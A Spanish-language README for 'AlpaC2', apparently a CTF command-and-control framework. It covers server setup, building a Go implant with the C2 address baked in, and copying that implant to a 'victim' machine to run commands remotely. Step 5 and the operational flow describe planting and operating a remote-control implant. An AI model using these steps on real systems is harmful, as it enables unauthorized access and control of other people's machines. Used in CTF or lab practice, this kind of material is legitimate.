# AlpaC2 — CTF Command & Control Framework

## Componentes

```
Servidor C2 (Ubuntu)          Víctima Linux
┌──────────────────┐          ┌─────────────────┐
│  FastAPI server  │◄─────────│  implant_linux  │
│  SQLite DB       │  HTTP    │  (binario ~5MB) │
│  Dashboard UI    │          │  sin deps       │
└──────────────────┘          └─────────────────┘
        │ WebSocket
  Navegador (tú)
```

---

## PASO 1 — Configurar tu IP pública

**Solo hay un lugar donde configurar la IP: la variable `C2_URL` al compilar.**

Tu IP pública es la IP del servidor Ubuntu que tiene el C2. El implant compilado
tiene esa IP bakeada dentro — no necesita ningún archivo de config en la víctima.

```bash
# Averiguar tu IP pública desde el servidor Ubuntu:
curl -s ifconfig.me
# Ejemplo: 203.0.113.42

# Esa IP se usa como C2_URL en el paso 3 (compilación).
```

---

## PASO 2 — Preparar el servidor Ubuntu

### 2a. Copiar el proyecto al servidor

Desde tu máquina local, sube la carpeta del proyecto al servidor Ubuntu:

```bash
# Opción A — SCP (desde tu máquina local)
scp -r /ruta/local/alpac2 usuario@203.0.113.42:/opt/alpac2

# Opción B — rsync (más rápido si el servidor ya tiene archivos)
rsync -av /ruta/local/alpac2/ usuario@203.0.113.42:/opt/alpac2/
```

Conéctate al servidor:
```bash
ssh usuario@203.0.113.42
cd /opt/alpac2
```

### 2b. Instalar Python y dependencias del servidor C2

```bash
sudo apt update
sudo apt install -y python3 python3-pip python3-venv

# Crear entorno virtual
python3 -m venv venv
source venv/bin/activate

# Instalar dependencias
pip install -r server/requirements.txt

# Verificar
python3 -c "import fastapi, uvicorn; print('OK')"
```

### 2c. Instalar Go (para compilar el implant)

```bash
sudo apt install -y golang-go
go version
# Necesitas >= go1.21
```

> Si `apt` instala una versión vieja (< 1.21), instala la última manualmente:
> ```bash
> wget https://go.dev/dl/go1.22.3.linux-amd64.tar.gz
> sudo rm -rf /usr/local/go
> sudo tar -C /usr/local -xzf go1.22.3.linux-amd64.tar.gz
> echo 'export PATH=$PATH:/usr/local/go/bin' >> ~/.bashrc
> source ~/.bashrc
> go version   # debe mostrar go1.22.3
> ```

---

## PASO 3 — Compilar el implant Linux

```bash
cd alpac2/implants/linux

# Compilar con tu IP pública bakeada dentro del binario
C2_URL=http://203.0.113.42:8080 bash build.sh

# El script produce:
#   ../../dist/implant_linux_amd64   ← para x86_64 (la mayoría de sistemas)
#   ../../dist/implant_linux_arm64   ← para ARM (Raspberry Pi, etc.)
```

Para cambiar también la API key (recomendado):
```bash
C2_URL=http://203.0.113.42:8080 C2_KEY=mi_clave_secreta bash build.sh
```

> **¿Cuándo recompilar?**
> Cada vez que cambie tu IP pública o la API key. El binario lleva la URL dentro.

---

## PASO 4 — Levantar el servidor C2

### 4a. Abrir el puerto en el firewall

```bash
sudo ufw allow 8080/tcp
sudo ufw status   # verificar que aparece 8080
```

### 4b. Arrancar el servidor

Desde `/opt/alpac2` en el servidor Ubuntu:

```bash
cd /opt/alpac2
source venv/bin/activate

uvicorn server.main:app --host 0.0.0.0 --port 8080
```

Verás en consola algo como:
```
INFO:     Started server process [12345]
INFO:     Uvicorn running on http://0.0.0.0:8080
INFO:     C2 server started
```

Verificar que responde (desde el mismo servidor):
```bash
curl http://localhost:8080/api/stats
# → {"total_sessions":0,"online_sessions":0,"pending_tasks":0}
```

**Dashboard** (abre en tu navegador): `http://203.0.113.42:8080`  
**API docs / Swagger**: `http://203.0.113.42:8080/docs`

---

### 4c. Correr el servidor en background (para CTF / sesión larga)

**Opción 1 — tmux** (recomendado, puedes volver a conectarte):
```bash
# Instalar tmux si no está
sudo apt install -y tmux

# Crear sesión
tmux new -s alpac2

# Dentro del tmux: arrancar servidor
cd /opt/alpac2
source venv/bin/activate
uvicorn server.main:app --host 0.0.0.0 --port 8080

# Desconectarse sin matar el proceso: Ctrl+B, luego D
# Volver a la sesión más tarde:
tmux attach -t alpac2
```

**Opción 2 — nohup** (más simple, logs a archivo):
```bash
cd /opt/alpac2
source venv/bin/activate
nohup uvicorn server.main:app --host 0.0.0.0 --port 8080 > alpac2.log 2>&1 &

echo "PID: $!"          # guarda este PID para matar el proceso después
tail -f alpac2.log       # ver logs en tiempo real
```

**Parar el servidor:**
```bash
# Si usas nohup, mata por PID:
kill <PID>

# O busca el proceso:
pkill -f "uvicorn server.main"
```

---

## PASO 5 — Ejecutar el implant en la víctima Linux

Copia el binario a la máquina víctima (por cualquier medio: scp, wget, netcat, etc.):

```bash
# Desde el servidor C2, subir al target:
scp dist/implant_linux_amd64 usuario@IP_VICTIMA:/tmp/

# En la máquina víctima:
chmod +x /tmp/implant_linux_amd64
/tmp/implant_linux_amd64
```

El implant:
1. Se registra automáticamente en el C2
2. Aparece en el dashboard en segundos
3. Envía heartbeat cada 30s
4. Consulta tareas pendientes cada 5s

**No necesita Python, Go, ni nada instalado en la víctima.** El binario es autocontenido.

---

## Flujo operacional

```
1. Tú (dashboard) → envías comando "id"
2. AlpaC2 crea tarea con status: pending
3. Implant (cada 5s) consulta tareas pendientes
4. Implant ejecuta "id", reporta resultado
5. Dashboard muestra output en tiempo real (WebSocket)
```

**Si el implant se desconecta:** las tareas pendientes persisten en SQLite.
Al reconectar, el implant las recoge y ejecuta automáticamente.

---

## Resumen de archivos

```
alpac2/
├── server/               Servidor C2 (FastAPI + SQLite)
│   ├── main.py           App, WebSocket, watchdog de heartbeat
│   ├── database.py       SQLite (tablas sessions + tasks)
│   ├── models.py         Modelos de request
│   ├── ws_manager.py     Broadcast WebSocket al dashboard
│   └── routes/
│       ├── sessions.py   Register, heartbeat, comandos, historial
│       └── tasks.py      Resultados de tareas, estado
├── implants/
│   └── linux/
│       ├── implant.go    Implant Go → binario estático
│       ├── go.mod
│       └── build.sh      Script de compilación cross-platform
├── dashboard/
│   └── index.html        UI (Vanilla JS + WebSocket, archivo único)
├── dist/                 Binarios compilados (generado por build.sh)
│   ├── implant_linux_amd64
│   └── implant_linux_arm64
└── scripts/
    ├── setup.sh          Instala dependencias Python
    └── start.sh          Levanta uvicorn
```

---

## API Reference

| Método | Ruta | Descripción |
|--------|------|-------------|
| GET    | `/api/sessions` | Lista sesiones |
| POST   | `/api/sessions/register` | El implant se registra |
| POST   | `/api/sessions/{id}/heartbeat` | Keep-alive del implant |
| GET    | `/api/sessions/{id}/tasks` | Implant consulta tareas pendientes |
| POST   | `/api/sessions/{id}/command` | Operador envía comando |
| GET    | `/api/sessions/{id}/history` | Historial de tareas |
| POST   | `/api/tasks/result` | Implant reporta resultado |
| POST   | `/api/tasks/{id}/start` | Marca tarea en progreso |
| GET    | `/api/stats` | Contadores globales |
| WS     | `/ws` | Dashboard tiempo real |

---

## Sprints

- [x] Sprint 1 — Servidor + implant Linux (binario estático) + Dashboard
- [ ] Sprint 2 — Implant Windows (.exe), filtros de UI, mejoras tracker
- [ ] Sprint 3 — Sistema de pivote/relay
